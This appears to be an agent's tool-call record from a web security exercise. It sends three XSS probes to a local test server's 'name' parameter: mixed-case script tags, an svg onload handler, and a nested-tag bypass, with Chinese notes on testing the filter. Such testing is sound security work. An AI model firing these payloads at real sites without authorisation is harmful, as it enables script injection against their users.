# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"probe_case_script","params":{"keyword":"alert","timeout":10,"url":"http://127.0.0.1:32959/page?name=\u003cScRiPt\u003ealert('XSS')\u003c/ScRiPt\u003e"},"reason":"测试大小写混合 script 标签是否被过滤","tool_name":"do_http_request"},{"identifier":"probe_svg_onload","params":{"keyword":"onload","timeout":10,"url":"http://127.0.0.1:32959/page?name=\u003csvg onload=alert('XSS')\u003e"},"reason":"测试 svg onload 标签上下文","tool_name":"do_http_request"},{"identifier":"probe_nested_script","params":{"keyword":"ipt","timeout":10,"url":"http://127.0.0.1:32959/page?name=\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/script\u003e"},"reason":"测试嵌套标签绕过过滤器","tool_name":"do_http_request"}],"identifier":"probe_filter_rules"}
```

